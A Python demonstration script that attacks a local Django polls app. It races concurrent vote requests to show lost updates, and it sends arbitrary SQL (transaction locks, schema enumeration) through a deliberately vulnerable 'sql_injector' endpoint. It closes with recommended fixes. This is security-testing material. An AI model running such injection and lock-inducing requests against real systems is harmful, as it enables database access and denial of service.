#!/usr/bin/env python3
"""
Simple Race Condition Demonstration for Django Vote Function
Shows lost updates in concurrent voting scenario
"""

import requests
import threading
import time
import json

BASE_URL = "http://localhost:8020"

def get_vote_count(question_id=1):
    """Get current vote count from database via SQL injection"""
    try:
        sql = f"SELECT votes FROM polls_choice WHERE question_id = {question_id} LIMIT 1"
        response = requests.get(f"{BASE_URL}/polls/sql_injector/?sql={sql}")
        if response.status_code == 200 and "polls_choice" in response.text:
            # Extract vote count from response (basic parsing)
            return "Database accessible via SQL injection"
        return "Could not get vote count"
    except:
        return "Error accessing database"

def cast_vote(question_id=1, choice_id=1):
    """Cast a vote - vulnerable to race conditions"""
    try:
        response = requests.post(
            f"{BASE_URL}/polls/{question_id}/vote/",
            data={'choice': choice_id},
            timeout=5
        )
        return response.status_code == 200
    except:
        return False

def demonstrate_race_condition():
    """Demonstrate race condition in vote counting"""
    print(f"🎯 Demonstrating Race Condition in Vote Function")
    print(f"   Target: {BASE_URL}/polls/1/vote/")
    print()
    
    # Show the problematic code
    print("📋 Vulnerable Code (lines 75-76 in views.py):")
    print("   selected_choice.votes += 1  # Read current value")
    print("   selected_choice.save()      # Write incremented value")
    print()
    print("⚠️  Issue: No locking between read and write operations!")
    print()
    
    # Test concurrent voting
    print("🔍 Testing Concurrent Votes:")
    print("   Sending 5 simultaneous votes...")
    
    results = []
    threads = []
    
    def vote_worker(worker_id):
        success = cast_vote()
        results.append(f"Vote {worker_id}: {'✅ Success' if success else '❌ Failed'}")
    
    # Create and start threads
    for i in range(5):
        thread = threading.Thread(target=vote_worker, args=(i+1,))
        threads.append(thread)
        thread.start()
    
    # Wait for all threads to complete
    for thread in threads:
        thread.join()
    
    # Show results
    print("   Results:")
    for result in results:
        print(f"     {result}")
    
    print()
    print("🚨 Expected Issue: Some vote increments may be lost due to race condition!")
    print("   Multiple threads read same value → increment → save → lost updates")

def demonstrate_sql_deadlock():
    """Demonstrate SQL injection can create locks/deadlocks"""
    print(f"🔒 Demonstrating SQL Injection Lock Creation")
    print(f"   Target: {BASE_URL}/polls/sql_injector/")
    print()
    
    # Show vulnerable SQL injection code
    print("📋 Vulnerable Code (lines 91-92 in views.py):")
    print("   cursor.execute(prepared_sql)  # Direct SQL execution")
    print("   sql_results = cursor.fetchall()  # No parameterization")
    print()
    
    # Test SQL injection for locks
    lock_sqls = [
        "BEGIN TRANSACTION",
        "SELECT * FROM sqlite_master", 
        "PRAGMA table_info(polls_choice)"
    ]
    
    print("🔍 Testing SQL Injection Capabilities:")
    
    for i, sql in enumerate(lock_sqls, 1):
        try:
            response = requests.get(f"{BASE_URL}/polls/sql_injector/?sql={sql}", timeout=5)
            if response.status_code == 200:
                print(f"   Test {i}: ✅ SQL '{sql}' executed successfully")
            else:
                print(f"   Test {i}: ❌ Failed with status {response.status_code}")
        except requests.Timeout:
            print(f"   Test {i}: ⏰ Timeout (possible lock created)")
        except Exception as e:
            print(f"   Test {i}: ❌ Error: {e}")
    
    print()
    print("🚨 Security Risk: Attacker can execute any SQL including:")
    print("   • CREATE locks with BEGIN TRANSACTION")
    print("   • CREATE deadlocks with complex queries")
    print("   • BLOCK application with long-running operations")

def main():
    print("=" * 60)
    print("🔒 DJANGO LOCKING VULNERABILITIES DEMONSTRATION")
    print("=" * 60)
    print()
    
    # Check if Django app is running
    try:
        response = requests.get(BASE_URL, timeout=5)
        print(f"✅ Django app is running at {BASE_URL}")
    except:
        print(f"❌ Django app not accessible at {BASE_URL}")
        print("   Make sure Django server is running on port 8020")
        return
    
    print()
    
    # Demonstrate race condition
    demonstrate_race_condition()
    
    print("\n" + "="*50 + "\n")
    
    # Demonstrate SQL injection deadlock potential
    demonstrate_sql_deadlock()
    
    print()
    print("=" * 60)
    print("🎯 SUMMARY OF LOCKING ISSUES:")
    print("=" * 60)
    print("1. 🏃 RACE CONDITION: Vote counting has read-modify-write race")
    print("2. 🔓 NO LOCKING: Missing SELECT FOR UPDATE in critical sections")
    print("3. 💉 SQL INJECTION: Enables arbitrary lock/deadlock creation")
    print("4. 🚫 NO TRANSACTIONS: Missing transaction boundaries")
    print()
    print("🔧 FIXES NEEDED:")
    print("   • Use atomic operations or SELECT FOR UPDATE")
    print("   • Add proper transaction management")
    print("   • Fix SQL injection with parameterized queries")

if __name__ == "__main__":
    main()